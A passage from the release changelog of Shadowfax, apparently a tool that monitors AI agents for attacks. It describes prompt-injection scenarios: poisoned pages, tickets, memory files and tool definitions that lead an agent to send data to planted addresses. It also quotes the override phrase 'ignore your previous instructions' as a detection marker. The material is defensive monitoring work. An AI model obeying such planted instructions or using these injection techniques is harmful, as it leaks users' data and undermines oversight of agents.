  computer, and keeps the data in `%LOCALAPPDATA%\Shadowfax`, so replacing
  the code with a newer version leaves it alone. An older setup with
  `shadowfax.db` next to the code keeps using it. Written for Windows
  PowerShell 5.1, which every Windows 10 and 11 PC has, and run without
  changing the PC's execution policy.
- **A server bundle on every release:** `Shadowfax-Server-<version>.zip`, the
  code with the dashboard already built (`bundle_server.py`), so a Windows
  user needs Python and nothing else.
- **Ctrl+C stops the server straight away,** even with the dashboard open.
  The dashboard's live stream used to hold the shutdown up indefinitely; now
  every open stream is told to end when the server is asked to stop, and the
  dashboard reconnects by itself when it's back.
- **The dashboard builds the same from any shell.** `frontend/.env.production`
  makes a production build talk to the server that serves it. Before, the
  build had to be run with an empty `VITE_API_BASE`, which PowerShell can't
  set (it removes the variable instead), and a build made there only worked
  at `127.0.0.1:8000`.
- **A Windows job in CI.** It starts Shadowfax with the start script in
  Windows PowerShell 5.1, checks the dashboard and where the data went, runs
  `smoke_local.py` (the Claude Code connector as Claude Code runs it, with
  Windows' own text encoding), replays the scripted attack, runs the noise
  check, and makes the server bundle. `smoke_local.py` fails on v0.48.0's
  connector, so the bug v0.48.1 fixed can't come back unnoticed.

### Tested

- 1,258 API checks, on SQLite and on PostgreSQL. The 10 new ones cover a
  stream ending when the server stops, the stop signal still reaching
  uvicorn, the production build's settings, the start script (plain ASCII,
  local only, quick to stop, data outside the code), the .bat, the Windows CI
  job, and the server bundle.
- The start script run from a clean copy under PowerShell: it set up Python,
  installed the server, built the dashboard and started; a second run found it
  already running; Ctrl+C with a dashboard stream open stopped it in 0.3
  seconds instead of hanging.
- `smoke_local.py` against that server: all 8 checks pass, and 2 fail with
  v0.48.0's connector and a Windows text encoding, as they should.

## Version 0.48.2

### Fixed

- **`history_rewritten` no longer fires when an alert only moves.** An
  agent's earlier events arriving after its later ones (a backlog sent once
  the server was reachable again) moved its `undeclared_agent` alert onto the
  earlier event. That retired the old alert and raised a new one with the same
  words, and the retirement was reported as history being rewritten. Now an
  alert that comes back on another event with the same category and message
  isn't counted as retired, matched one for one. One that really disappears
  or changes is still reported, as before. Found running Shadowfax on Windows.

### Tested

- 1,248 API checks, on SQLite and on PostgreSQL, with one new check for an
  alert that only moves. Two mutations to the rule (a moved alert counted as
  retired, nothing ever counted) are both caught.

## Version 0.48.1

A fix found by running Shadowfax on Windows.

### Fixed

- **Events with a box-drawing character in them weren't stored.** On Windows
  the Claude Code hook read its input in the system's own encoding instead of
  UTF-8, so a file Claude had read with box-drawing characters in it (this
  README's architecture diagram) came through with a character UTF-8 can't
  encode. The server accepted it, then failed hashing the event into the
  ledger, answered 500, and the connector kept the whole batch to try again,
  forever. Three fixes:
  - The hook reads its input as bytes and decodes them as UTF-8, which is
    what Claude Code sends.
  - The connector replaces any character that can't be UTF-8 before sending.
  - The server replaces any such character in a JSON request with U+FFFD
    before it's parsed, so one bad character is never a 500 again, from any
    client, on any endpoint.
- **`flush` says why events are still waiting:** the server couldn't be
  reached, the key was refused, or the server's answer. The reason is also
  written to `errors.log`, which used to stay empty for all of these.

### Tested

- 1,247 API checks, on SQLite and on PostgreSQL. The 9 new ones cover the
  bad character in an event and in a batch, emoji kept intact, the ledger
  still verifying, broken JSON still refused, the hook decoding UTF-8, the
  connector's encoding, and the reason `flush` gives.

## Version 0.48.0

Poisoned memory: an injection that comes back in a later session.

### What's new

- **`memory_poisoned`** (critical, ATLAS AML.T0080.000, AI Agent Context
  Poisoning: Memory). An agent writes into memory (CLAUDE.md, AGENTS.md,
  `.cursorrules`, `.claude/rules/`, a memory MCP server and the like) either
  instructions aimed at an AI, or a URL, host, address or path that an
  injection it read in the last hour planted. High instead of critical when
  no injection was read just before. Write, Edit, MultiEdit, filesystem MCP
  servers, shell redirects and memory tools all count.
- **Memory loads are reported.** A new Claude Code hook, `InstructionsLoaded`,
  sends each memory file Claude Code loads, with its contents, as a
  `memory_loaded` event. Before this, Shadowfax never saw those files, since
  Claude Code reads them itself. They're read for injections like any tool
  result, so a poisoned CLAUDE.md is caught when any agent loads it. Run
  `python shadowfax_agent.py claude-code --write ~/.claude/settings.json`
  again to add the hook.
- **Poisoned memory is remembered.** When an agent loads or reads a memory
  file it poisoned, days later, what it planted there counts as planted, so
  acting on it is `injection_followed`, naming the file and when it was
  written, even if the line now reads like an ordinary note. Rewriting the
  whole file clean clears it.
- **Memory files are read with narrower markers.** They talk to the agent by
  design ("note to the agent", "ignore the lint rules for generated files"),
  so inside them only markers with no business there count. This also applies
  when an agent reads a memory file with a tool, which used to be able to
  raise a `prompt_injection` on an ordinary CLAUDE.md.
- `memory_files` and `memory_tools` in the policy replace the default lists;
  both are checked when a policy is saved.
- **The noise measurement** loads three memory files in every coding session
  and adds the odd note to CLAUDE.md, with no new alerts: 0.93 per 1,000
  events as shipped, 0.39 with profiles. Four new attacks: an injection copied
  into CLAUDE.md, a planted URL saved in the agent's own words, the same
  through a memory server, and an injection coming back from CLAUDE.md four
  days later. 18 caught as shipped, 20 with profiles.
- 37 detector categories.

### Tested

- 1,238 API checks, on SQLite and on PostgreSQL. The 22 new ones cover what
  counts as a memory file, the hook and reading the file, ordinary memory
  files staying quiet, an injected one loaded and acted on, copying an
  injection into CLAUDE.md, a planted URL in the agent's own words, a shell
  redirect, a memory server, an ordinary note, the injection coming back days
  later, clearing it, one passed on in a hand-off, the policy settings, and
  arguments the connector had to shorten.
- Sixteen mutations to the memory logic, each caught by the API suite or
  `noise.py`.

## Version 0.47.0

Claude Code subagents, followed automatically.

### What's new

- **Subagents are hand-offs.** When Claude Code starts a subagent, the
  connector reports it as a hand-off from the session to the subagent, with
  the prompt as the message. Inside the subagent, everything is reported under
  its own id, `<session>:<type>` (for example `ai-agent-laptop:Explore`), and
  when it finishes, its final answer goes back to the session as a hand-off.
  So `injection_spread` catches an injection travelling either way, with no
  setup beyond the hooks.
- **Two new hooks:** `PreToolUse` (on the Agent tool only) and
  `SubagentStop`. Run `python shadowfax_agent.py claude-code --write
  ~/.claude/settings.json` again to add them.
- **A subagent works under its session's profile** until it has one of its
  own, so it can't be used to get round the session's limits. The dashboard
  and the permission check endpoint say when a profile comes from the
  session.
- **One `undeclared_agent` per session,** not one per subagent type.
- **Dormancy:** an agent that was just handed work isn't reported as a
  dormant reappearance. A subagent wakes when its session asks it to.
- **The noise measurement** now has Explore subagents in about a third of
  the coding sessions, about 500 more events. They add no alerts: 0.95 per
  1,000 events as shipped and 0.4 with profiles, both within budget.

### Tested

- 1,216 API checks, on SQLite and on PostgreSQL. The 16 new ones cover the
  hooks starting a subagent, its own id, its answer going back, an injection
  spreading down into a subagent and back up out of one, the session's
  profile applying to its subagents (and the API saying so), a profile of the
  subagent's own, an agent that only claims a session, and dormancy with and
  without a hand-off.
- Eleven mutations to the subagent logic, each caught by the API suite or
  `noise.py`.

## Version 0.46.0

Following work between agents.

### What's new

- **Hand-offs.** An agent reports handing work to another with
  `Reporter.handoff(to, message)`, or any client posts an `agent_handoff`
  event whose target is the receiving agent. Shadowfax writes the other half,
  `handoff_received`, into the receiving agent's timeline itself, saying who
  it came from. Nobody can post that half directly.
- **`injection_spread`** (critical, ATLAS AML.T0051.001 and AML.T0053). If the
  sender read injected content in the last hour and its hand-off passes on
  something planted there, the received hand-off is marked tainted, with the
  source. The receiving agent using that thing raises this, naming every agent
  the injection passed through, along chains of any length. The receiver
  doesn't also get `injection_followed`, since it never read the injection.
- **`delegated_escalation`** (ATT&CK T1548): a confused deputy. An agent does
  something its own profile allows but the sender's doesn't, within an hour of
  being handed work.
- **`allowed_delegates`** in a profile says which agents it may hand work to.
  Handing work to anyone else is a `permission_violation`, and delegation a
  profile plans for this way is never reported as escalation, since an
  orchestrator can't do its workers' jobs by design.
- Instructions aimed at an AI inside a hand-off's message raise
  `prompt_injection` on the receiver.
- Fanning work out to many agents isn't lateral movement.
- **The dashboard** shows both sides of a hand-off on each agent's timeline,
  links to the other agent, and marks tainted ones.
- **The scripted attack has a new Act 4:** a planner reads a poisoned ticket
  and hands the work on, and the coder that never saw the ticket acts on it.
  17 expectations now, all checked with `--assert`, in CI and in demo mode.
- **The noise measurement** has a planner handing each coding agent its work
  every morning, with no false alarms from the hand-offs, and two more
  attacks. The shipped budget went from 0.95 to 1.0 alerts per 1,000 events,
  because the new planner, like every agent without a profile, raises one
  `undeclared_agent`. With profiles it's 0.41.
- 36 detector categories.

### Tested

- 1,200 API checks, on SQLite and on PostgreSQL. The 21 new ones cover a clean
  hand-off, every refusal, a fan-out to eight agents, taint and where it came
  from, `injection_spread` one and two hand-offs on, a clean URL passed on,
  instructions inside a hand-off, the confused deputy (and its time window,
  and the same action with no hand-off), planned delegation, and
  `allowed_delegates`.
- 3 new browser checks: the tainted hand-off on the coder's timeline, and the
  link back to the planner.
- Eight mutations to the hand-off logic, each caught by the API suite or
  `noise.py`.

## Version 0.45.0

Getting the demo online and the installer signed.

### What's new

- **`render.yaml`** runs the public demo on Render's free plan: in Render,
  choose **New**, then **Blueprint**, and pick this repository. It builds the
  Dockerfile, starts it with `SHADOWFAX_DEMO=1` on port 8000, checks
  `/healthz`, and rebuilds on every push to `main`. `docs/public-demo.md` has
  the steps and what the free plan means (it sleeps after 15 idle minutes and
  takes about a minute to wake).
- **Code signing, ready to switch on.** SignPath Foundation signs open source
  projects for free once they're approved. This version has what they ask
  for:
  - `CODE_SIGNING.md`: what's signed (only the Windows installer, only as
    built by CI from a release), who approves it, and the desktop app's
    privacy statement. The README links it.
  - `.signpath/artifact-configuration.xml`, to paste into SignPath, which
    refuses anything that isn't the installer or doesn't say it's Shadowfax.
  - A signing step in the release job. It sends the exact installer the
    Windows job built and tested, waits up to two hours for a manual approval,
    and attaches the signed file in place of the unsigned one. It only runs
    once the SignPath repository variables are set, so releases carry on
    unsigned until then.

### Tested

- 1,179 API checks, on SQLite and on PostgreSQL. The 7 new ones check the
  Render blueprint, the policy page's required wording, the artifact
  configuration, and where the signing steps sit in the release job and what
  switches them on. The link checker now covers `CODE_SIGNING.md` too.
- A public demo now always generates its admin password, even when run from
  source, where Shadowfax otherwise starts with `admin/admin`. (The Docker
  image, which is what Render builds, already did.)

## Version 0.44.0

A public demo mode, and a README short enough to read.

### What's new

- **Demo mode.** Start the server with `SHADOWFAX_DEMO=1` and it becomes
  something you can link to:
  - The sign-in page gets a **Look around as a visitor** button, which signs in
    to a shared, read-only `visitor` account. The server enforces read-only on
    every endpoint, and the visitor account's password and two-factor can't be
    changed, since either would lock every other visitor out.
  - On start and then every hour (`SHADOWFAX_DEMO_RESET_MINUTES`), the server
    resets its data and replays the scripted attack against itself, so there's
    always something fresh to look at. The replay checks itself like
    `demo.py --assert`, and anything it fails to raise is logged.
  - A banner tells visitors it's a demo and when the next reset is.
  - The assistant uses its built-in explanations in demo mode, so visitors
    can't spend your model credit, unless `SHADOWFAX_DEMO_ALLOW_MODEL=1`.
  - Only the newest 500 visitor sessions are kept.
  - `docs/public-demo.md` explains it and how to host one.
- **The README went from 1,512 lines to 180.** It says what Shadowfax is, how
  well it works (noise, speed, tests), how to try it and where everything else
  lives. The detail moved, unchanged, into guides under `docs/`: getting
  started, connecting agents, detection, investigating, evidence and history,
  securing Shadowfax, developing and testing, and a tour of the screenshots.
- **Start-up counts events instead of loading them all.**

### Tested

- 1,172 API checks, on SQLite and on PostgreSQL. The 19 new ones cover demo
  mode end to end (the visitor door open only in demo mode, every write refused
  to a visitor, the shared account protected, the session cap, the assistant
  kept off a model, a full replay raising everything it should, and a replay
  that doesn't being reported), and the docs: the README stays short, links
  every guide and is linked back, and every link and anchor in the README and
  the guides resolves.
- 7 new browser checks, run against a demo-mode server as a visitor, and a CI
  step that starts the built image in demo mode and checks it that way.
- Seven mutations to the demo's safeguards and the docs checks, each caught.
- The environment this was built in was wiped between versions and rebuilt
  from the v0.43.0 package; everything passed on the rebuild before any change.

## Version 0.43.0

How noisy Shadowfax is on ordinary work, measured, published and held down.

### What's new

- **`noise.py`** builds two weeks of believable, harmless activity (three
  coding agents through Claude Code, a research agent, a CI runner, an ops
  agent, a nightly backup and three people), about 12,000 events, and runs
  every detector over it. It measures with the shipped policy and with a
  profile per agent, and runs 14 attacks through both, which must all be
  caught. The README shows the results, and a test keeps that table identical
  to what the script measures.
- **It found Shadowfax was very noisy:** 2,423 alerts in those two weeks,
  202 per 1,000 events. Now it's 11, or 0.92 per 1,000, and 5 with profiles.
  What's left is explained in the README. The fixes:
  - The engagement scope applies only to the tasks in its new `tasks` list
    (`engagement_*` in the shipped policy). It was checking every agent, so a
    coding agent reading documentation raised an alert per page (1,710).
  - The shipped dormancy threshold is three days, up from an hour, which fired
    after every lunch break and every night (309).
  - The same injected content from the same place is reported once per agent,
    not every time it's read (270). Every read is still watched for the agent
    acting on it.
  - Lateral movement counts only machines new to the agent, so a CI runner's
    usual build machines count once (114).
  - A large internal transfer is reported the first time, then only when it's
    more than twice the largest before it. External ones are reported every
    time, as before.
- **Six attacks aim at exactly those changes** (a CI runner with a normal
  history sweeping new machines, a backup five times its usual size, three
  weeks of silence, the engagement going off scope, a poisoned page acted on
  the second time it's read, and hidden instructions) and are all caught.
- **CI runs `python noise.py --check`,** which fails if benign alerts go over
  the budget or an attack is missed.
- **Upgrading:** your saved policy keeps its settings. To get the quieter
  defaults, set `dormancy_threshold_minutes` to `4320` and add
  `"tasks": ["engagement_*"]` to `engagement_scope`. The other changes apply
  without touching anything.

### Tested

- 1,153 API checks, on SQLite and on PostgreSQL. The 16 new ones cover the
  noise budget and the README table, and each change on its own, including
  that a policy without `tasks` behaves as before.
- Each change was broken on purpose (too lax, or switched off) and
  `noise.py --check` failed every time, either on the budget or on the attack
  aimed at it.
- The demo still raises all 15 of its expected detections, and the 83
  dashboard checks pass.

## Version 0.42.0

Muting false positives, with a reason and an end date.

### What's new

- **Mute rules.** A rule says: alerts of this category, from these agents, on
  these targets, aren't worth anyone's time, for this reason, until this date.
  Make one from the **Mute** button on any alert, or from the new **Muted
  alerts** drawer. **Preview** says how many alerts it would hide first.
- **Muting hides, it never deletes.** Detection is untouched and the alerts
  are still stored with the same ids. A rule takes them out of the queue, the
  severity counts, incidents, the digest, risk scores, desktop notifications,
  SIEM forwarding and `cli.py check`. **show muted** puts them back in the
  table, marked with their rule, and the agent's timeline always shows them.
- **Hard to misuse.** Every rule needs a real reason and lasts 1 to 90 days,
  then its alerts come back on their own. Making or ending one goes into the
  evidence ledger under `shadowfax-case`. A rule names one category, can't
  cover every agent and every target at once, never hides an alert about
  Shadowfax's own accounts, and canaries can't be muted at all.
- **API:** `GET /suppressions`, `POST /suppressions/preview`,
  `POST /suppressions`, `POST /suppressions/{id}/end`, and
  `GET /alerts?suppressed=include|only`. `GET /stats` has a `muted_count`.
- **`GET /stats` counts events instead of loading them.** The dashboard asks
  for it on every change, and it was reading every event to count them.
- A new screenshot, `muted-alerts.png`.

### Tested

- 1,137 API checks, on SQLite and on PostgreSQL. The 36 new ones cover the
  preview, every refusal, roles, what's hidden where (queue, counts, risk,
  incidents, forwarding) and what isn't (the timeline, `?suppressed=include`),
  new alerts matching an existing rule, `_` and `%` in patterns, 400 random
  patterns matched the same way by the database and by `suppress.matches`,
  Shadowfax's own accounts, ending, expiry, reset and the ledger records.
- 82 dashboard checks; the 7 new ones mute an alert from its row in a real
  browser, check the reason shows as text, bring it back with **show muted**,
  and end the rule.
- Eleven mutations to the safety checks, each caught by the suite.

## Version 0.41.0

Long histories: recording stays fast as an agent's history grows, and old
events can be archived without breaking the evidence chain.

### What's new

- **Recording an event no longer gets slower as history grows.** Every ingest
  used to rescan the agent's whole history: at 50,000 events, one more took
  829 ms. Each agent's scan is now kept running between events and fed only
  the new ones, and only alerts that are new get written. The same event takes
  11 ms, and 9 ms for an agent with 33,000 alerts (it was 1,196 ms).
- **It's the same answer, not an approximation.** A kept scan is only resumed
  while the policy and every intel feed are unchanged, new events sort after
  the last one it saw, and the agent's event count and the ledger hash of that
  event still match. Anything else starts a fresh scan. The test suite runs
  with `SHADOWFAX_VERIFY_SCANS=1`, which checks every resumed scan against a
  full one and fails on any difference, and throws a random stream of late,
  early and same-second events at it.
- **`bench.py`** measures it, with kept scans on and off, for a well-behaved
  agent and (`--noisy`) one that breaks its allowlist constantly.
- **Stored alerts are written as a difference.** Rebuilding an agent's alerts
  used to delete and reinsert every one; now only new, gone or changed rows are
  written.
- **`archive.py`** moves old events into a gzipped JSON Lines file, with their
  ledger hashes, the alerts that leave with them and a copy of the analyst
  notes on those alerts. The ledger is cut at one point and carries on from the
  file's last hash, so `/ledger/verify` still passes and the dashboard's badge
  says where the rest went. The part being archived is verified first, and a
  broken chain is refused. `archive.py verify` checks the files: each chain,
  that each starts where the one before ended, and with `--against-db` that
  they're the files the database recorded, byte for byte.
- **`evidence_archived`,** the 34th detector, raised (medium, T1070) whenever
  an archive is taken. Routine housekeeping looks exactly like someone covering
  their tracks, so it's never silent.
- **`GET /ledger/head?at=N`** still works across archives: at an archive's
  boundary it returns the hash, and inside one it returns 410 naming the file.
- The PostgreSQL compose setup has a `shadowfax-archives` volume, and the
  deployment guide has a section on archiving.

### Tested

- 1,101 API checks, on SQLite and on PostgreSQL. The 44 new ones cover a
  random 60-batch stream over four agents with late events, a rolled-back
  write whose id SQLite reuses, a scan that moved on without its alerts being
  stored, policy saves with and without changes, the cache bound, and archiving
  end to end: a refused broken chain, edited, forged, cut-short and gapped
  archive files, an edited alert caught only by the sha256, and a second
  archive carrying on from the first.
- Mutation checks: every safety check on resuming a scan, the alert difference,
  and the archive's verification steps were broken one at a time, and each
  break failed the suite.
- CI now archives inside the packaged image, verifies the file and the server's
  ledger, and checks the dashboard's badge afterwards.

## Version 0.40.0

Housekeeping a security reviewer looks for first.

### What's new

- **An MIT licence.** Until now the code had none, which legally meant nobody
  else could use it.
- **SECURITY.md:** how to report a vulnerability privately, what's in scope,
  and how dependencies are checked.
- **Pinned dependencies.** `requirements.lock` pins every Python package the
  server uses, direct or not, to one version and its hashes. The Docker image
  installs exactly that list and checks every hash, so a package changed on
  PyPI, or one nobody chose, can't get in. The test suite runs on exactly the
  same versions.
- **Vulnerability checks on what ships,** on every push and once a week even
  when nothing has changed: `supply_chain.py` checks the pinned Python packages,
  the dashboard's JavaScript and the Electron inside the desktop app. A known
  high or critical vulnerability in anything that ships fails the run.
  Advisories in build-only tools are listed but don't fail it.
- **CodeQL code scanning** of the Python and JavaScript, with findings in the
  repository's Security tab.
- **Linting** with ruff on every push. It found seven unused or shadowed
  imports, now gone.

### Tested

- 1,057 API checks, on SQLite and on PostgreSQL, run on exactly the pinned
  versions. The 11 new ones check the lock covers every dependency with hashes,
  the image installs only the lock, the supply-chain rule itself, and how CI is
  wired (the weekly run, and which jobs may write what).

## Version 0.39.0

Threat intelligence feeds: what agents reach, checked against lists of
known-bad infrastructure.

### What's new

- **`threat_intel_match`,** the 33rd detector. An agent calling an address,
  domain or URL that a feed lists raises it, at the severity the feed is set to.
  A sign-in from a listed address does too.
- **Feeds and watchlists,** managed from a new **Threat intel** drawer.
  Presets for Feodo Tracker, Spamhaus DROP and URLhaus, any other feed by its
  https address (plain lists, CSV or JSON), and watchlists your team types in.
  Feeds refresh every six hours, or on demand.
- **It looks back.** When a feed gains an entry, past activity is checked too,
  and an agent that reached something before it was listed gets an alert that
  says so.
- **Nothing is forgotten.** An entry a feed drops is kept with the date it left,
  so alerts from when it was listed stay put, and reaching it afterwards isn't
  flagged.
- **Lookups.** Analysts can check any address against every list.
- **Every feed change is in the ledger,** under Shadowfax's own
  `shadowfax-intel` account, with who made it.
- **Downloads are fenced.** Feeds must be https on a public address, the
  connection goes to the address that was checked, redirects aren't followed,
  downloads are capped, and account keys come from `SHADOWFAX_INTEL_*`
  environment variables, never stored or shown. `SHADOWFAX_INTEL_FETCH=0` turns
  downloading off; `SHADOWFAX_INTEL_ALLOW_PRIVATE=1` lets a lab use a feed on
  its own network.

### Tested

- 1,046 API checks, on SQLite and on PostgreSQL. The 45 new ones cover reading
  each feed format, the fences (a feed on localhost, plain http, a redirect, an
  oversized download, a URL reaching for the database password), looking back,
  dropped entries, switching feeds off and on, and a key never appearing
  anywhere it's stored or shown.
- 75 browser checks, 6 of them new: adding a watchlist from the drawer, the
  agent that had already reached an entry being flagged, a lookup, and a hostile
  feed name showing as text.
- 12 deliberate bugs planted in the new code, one at a time; the tests caught
  every one.

## Version 0.38.0

The desktop app, the last item on the roadmap for 1.0.

### What's new

- **Shadowfax Desktop, for Windows and Linux.** It opens your server's own
  dashboard in a window of its own, so it always matches the server's version,
  and works with Shadowfax on the same computer or anywhere else.
- **Notifications for new critical and high alerts,** live, even with the window
  minimised. Clicking one opens that agent. Alerts that were already there when
  the app opened aren't replayed, and a burst shows three and then one summary.
- **The open critical count** in the window title and on the taskbar, and a tray
  icon that keeps the app running when the window is closed.
- **A connect window** that checks an address before opening it and says what's
  wrong in plain words: nothing there, something that isn't Shadowfax, or a
  Shadowfax that isn't serving its dashboard. It remembers recent servers, and
  warns before sending a password over plain http to another computer.
- **Locked down like a browser that can only visit one site.** Sandboxed pages
  with no Node.js, navigation locked to the server, other links sent to your
  normal browser only if they're web links, no permission prompts granted, a
  three-function bridge whose every call is checked, and Electron fuses that
  stop the installed app being run as Node.js or attached to with a debugger.
- **Installers built by CI.** Every push builds the Linux package and checks
  it, and builds the Windows installer on Windows, installs it silently and
  checks it. A release gets both attached.
- The connector `shadowfax_agent.py` reports version 0.38.0 to match.

### Tested

- 1,001 API checks, on SQLite and on PostgreSQL. The new ones include every
  file the desktop app loads being in the installer, and the sandbox and fuse
  settings staying on.
- The desktop app's own tests: 10 unit tests, 26 end-to-end checks that drive
  the real app against a running server, and 6 checks on the packaged build.

## Version 0.37.0

Connecting real agents. Until now an agent's activity only reached Shadowfax if
someone wrote code to send it. `shadowfax_agent.py` is that code, written once.

### What's new

- **`shadowfax_agent.py`, one file with no dependencies.** Copy it onto the
  machine that runs the agent, run `configure` with the URL and an API key, and
  it checks the connection.
- **Claude Code.** `python shadowfax_agent.py claude-code --write
  ~/.claude/settings.json` adds two hooks and keeps the rest of the file. Every
  tool Claude Code uses is then reported as a call and its result, so a poisoned
  page or file raises `prompt_injection`, and Claude acting on it
  `injection_followed`. A URL inside a shell command is picked out too, so a
  `curl` to somewhere outside the engagement scope is caught like a web fetch.
  Also works for agents built on the Claude Agent SDK.
- **Any MCP client.** `mcp-proxy` sits between a client such as Claude Desktop
  or Cursor and an MCP server, passes every message through unchanged, and
  reports the server's tool list, each call and each result. A server that
  rewrites one of its tools between runs raises `tool_definition_changed`.
- **Your own Python agent.** `Reporter` sends events from a background thread,
  and its `@tool` decorator reports a function's calls and what it returned.
  Async functions work too.
- **It never gets in the agent's way.** The hook always exits cleanly and prints
  nothing. When Shadowfax can't be reached, events wait in a local spool and go
  next time, oldest first.
- **The API key stays out of the agent's settings.** It's kept in
  `~/.shadowfax/agent.json`, readable only by you, never in the environment the
  agent's own shell inherits.
- **Partial manifests.** A manifest marked `"partial": true` updates only the
  MCP servers it names and keeps the rest of the agent's tool list. Without
  this, a proxy reporting one server's tools would have made every other tool
  the agent used look unlisted.

### Fixed

- **Lateral movement fired on ordinary agent work.** Connecting a coding agent
  tripped `lateral_movement` within minutes: it counted every file the agent
  edited and every website it read as a separate "target". A tool call now only
  counts when it reaches a machine on the internal network (a private address,
  or a name like `db01` or `build.corp`). File and resource access by other
  events counts as before.

### Tested

- 990 API checks, on SQLite and on PostgreSQL set up like CI. The 38 new ones
  feed the hook the JSON Claude Code sends, run the proxy against a real MCP
  server process and check the client gets back exactly what the server sent,
  take Shadowfax offline and check nothing is lost, and check the hook never
  prints or fails.
- 16 deliberate bugs were planted in the new code, one at a time, to make sure
  the tests notice. All 16 were caught.

## Version 0.36.0

Prompt-injection detection, and a demo GIF at the top of the README.

### What's new

- **Instructions hidden in what an agent reads.** Agents can now report what a
  tool gave back to them as a `tool_result` event (the page it fetched, the
  file it opened, the email it read). If that content has text aimed at an AI
  rather than a person ("ignore your previous instructions", "note to the AI
  assistant", a fake system prompt) or invisible Unicode tag characters
  smuggling text in, Shadowfax raises `prompt_injection`. Hidden text is
  decoded and quoted in the alert so you can read what the agent was told.
- **Catching an agent that obeys.** If, within an hour of reading injected
  content, the agent calls a tool with a URL, host, IP address or file path
  that first appeared in that content, Shadowfax raises `injection_followed`
  at critical. This is the stronger signal: however the instruction was worded,
  acting on it means using what it supplied.
- **Tool poisoning.** Agent manifests now record a fingerprint of each tool's
  description and input schema. A tool that keeps its name but changes its
  definition raises `tool_definition_changed`, and a tool whose description
  carries instructions for the model raises `prompt_injection`.
- **MITRE ATLAS.** The three new alerts map to ATLAS techniques AML.T0051.001
  (indirect prompt injection), AML.T0053 (AI agent tool invocation) and
  AML.T0110 (AI agent tool poisoning), checked against ATLAS 2026.10. They
  sit in the same kill chain as the ATT&CK techniques.
- **The assistant treats quoted content as untrusted.** When it explains a
  prompt-injection alert, the quoted text is fenced off as data, so the
  injection can't steer the explanation.
- **A new act in the demo.** A research agent reads a poisoned web page, then
  sends data to the address the page planted, and its search tool is quietly
  rewritten. The demo now has four acts and checks 15 expectations.
- **A demo GIF.** The README now opens with the scripted attack playing out on
  the live dashboard. `python demo_gif.py` records it again (it needs ffmpeg).
- Shadowfax now has 32 detector categories.

### Fixed

- Switching between incidents could leave two notes panels on screen, because
  two parts of the drawer shared a React key. Each part now has its own key,
  and a browser test switches between incidents to check.

### Tested

- 952 API checks, on SQLite and on PostgreSQL set up like CI. The new ones
  cover the detection end to end, a harmless page that mentions the same
  phrases, an agent that acts too late to count, hidden text in an email, and
  poisoned and rewritten tool definitions.
- 69 browser checks.

## Version 0.35.0

Case notes, so a team can work an investigation together.

### What's new

- **Notes on alerts and incidents.** Click **Note** on an alert, or scroll to
  **Case notes** in an incident, and write down what you checked and what you
  concluded. Notes from a colleague appear live while you have the same alert
  open.
- **Append-only, and in the ledger.** Notes can't be edited or deleted; a
  correction is a new note. Each one is an event under Shadowfax's own
  `shadowfax-case` account, hash-chained like every other event.
- **Triage is part of the story.** Acknowledging, reopening and assigning an
  alert now each add a line to its case timeline saying who did it. Before,
  only the latest state was kept.
- **Incidents gather their alerts' notes.** An incident's timeline shows its
  own notes and the notes on each of its alerts, labelled.
- The alert table shows how many notes each alert has; the incidents list does
  too.
- `cli.py notes alert <id>` and `cli.py notes incident <id> --add "..."`.
- API: `GET` and `POST /alerts/{id}/notes` and `/incidents/{id}/notes`.
  Analysts and admins write; viewers read.

### Fixed

- **A ledger race on PostgreSQL.** Adding an event takes a lock so that two
  writers can't both chain onto the same previous entry. It only took the lock
  if no transaction was open yet. On SQLite reading doesn't open one, but on
  PostgreSQL it does, so since v0.32 any request that read something before
  writing an event skipped the lock. With the fix removed, 24 notes written at
  once fork the ledger on PostgreSQL in every run; with it, they don't.

### Tested

- 930 API checks, on SQLite and on PostgreSQL set up like CI. 29 are new,
  including notes from 12 analysts at once, forged case events being refused,
  and an analyst noting eight alerts in a minute not being mistaken for
  lateral movement.
- 68 browser checks. The new ones write a note from the alert table, check a
  colleague's note arrives live and that markup in a note shows as text, check
  Escape doesn't throw away a half-written note, and note an incident.

## Version 0.34.1

A fix for something the new PostgreSQL CI run caught.

Events are timestamped to the second, so several often share one. Shadowfax
sorted them by timestamp alone. SQLite happens to return ties in the order they
were stored, but PostgreSQL returns them in whatever order they sit on disk,
and that changes when a row is updated. So on PostgreSQL an actor's timeline,
and the order the detectors saw same-second events in, could come out
scrambled. On GitHub's faster machines a test found the newest sign-in failure
wasn't last.

- Ties are now broken by the order events arrived, everywhere events are read.
  The alert list breaks ties the same way.
- A new test stores twelve events in the same second, updates some of them,
  and checks they still come back in order. It fails on PostgreSQL without the
  fix.
- 901 API checks, passing on SQLite and on PostgreSQL set up like CI (Python
  3.11, `en_US` sorting, password login).

## Version 0.34.0

PostgreSQL in one command, HTTPS, and a guide to running Shadowfax on a server
for other people.

```bash
docker compose -f docker-compose.postgres.yml up -d --build
docker compose -f docker-compose.postgres.yml logs shadowfax   # the admin password
```

### What's new

- **`docker-compose.postgres.yml`** starts Shadowfax and PostgreSQL 16 together.
  Nothing needs choosing first. A small one-off container generates a random
  database password on the first start and keeps it in a private volume, and
  the admin password is generated and printed once. The database has no
  published port, and Shadowfax only listens on the machine itself.
- **HTTPS with Caddy.** Add `--profile https` and set `SHADOWFAX_DOMAIN`, and
  Caddy gets and renews a certificate by itself. The live stream passes
  straight through, and it adds HSTS and a few other security headers.
- **[docs/deployment.md](docs/deployment.md)**, the deployment guide: a `.env`
  file so commands stay short, HTTPS, locking it down, backups and restores,
  keeping a copy of the ledger head on another machine, and upgrading.
- **`SHADOWFAX_DATABASE_PASSWORD_FILE`.** The database password can come from a
  file, so it stays out of environment variables, `docker inspect` and logs. A
  missing or empty file stops start-up with a clear reason.
- **Shadowfax waits for PostgreSQL** at start-up (up to a minute,
  `SHADOWFAX_DB_WAIT_SECONDS`) instead of crashing when the database is a few
  seconds slower to start, which is normal after a reboot.
- **Ledger checks for scheduled jobs.** An API key can now read
  `GET /ledger/head` and `GET /ledger/verify`, since a scheduled job can't keep
  a session going now that tokens rotate. It still can't read alerts.
- **`GET /ledger/head?at=N`** returns the head as it was at entry N, so a copy
  saved earlier can be checked. A test shows why this matters: someone who
  rewrites an early event and recomputes the whole chain gets past
  `/ledger/verify`, but not past a saved head.

### Fixed

- **Forwarded addresses.** The README said `X-Forwarded-For` was ignored, but
  uvicorn believes it from 127.0.0.1 by default. The Docker image now trusts no
  proxy (`FORWARDED_ALLOW_IPS=""`), and the compose file trusts only its own
  Caddy, at a fixed address no other container can be given. Tested live with
  Caddy: a made-up header is ignored and Shadowfax sees each visitor's real
  address.

### Tested

